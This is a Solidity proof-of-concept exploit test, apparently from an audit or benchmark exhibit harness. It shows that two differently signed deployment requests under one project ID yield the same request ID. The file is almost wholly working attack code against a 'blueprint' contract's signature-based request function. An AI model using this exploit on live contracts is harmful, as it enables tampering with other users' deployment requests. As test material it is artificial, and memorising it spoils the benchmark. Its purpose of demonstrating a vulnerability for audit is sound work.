// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address relayer = address(0xBEEF);
        _attacker(relayer);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory p1 = "proposal1";
        string memory u1 = "url1";
        string memory p2 = "proposal2";
        string memory u2 = "url2";

        bytes memory sig1 = _sign(pid, p1, u1, pk);
        bytes memory sig2 = _sign(pid, p2, u2, pk);

        vm.startPrank(relayer);
        bytes32 rid1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, p1, u1, sig1);
        bytes32 rid2 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, p2, u2, sig2);
        vm.stopPrank();

        assertEq(rid1, rid2, "requestID collision");
    }

    function _sign(bytes32 pid, string memory p, string memory u, uint256 pk) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, p, u);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
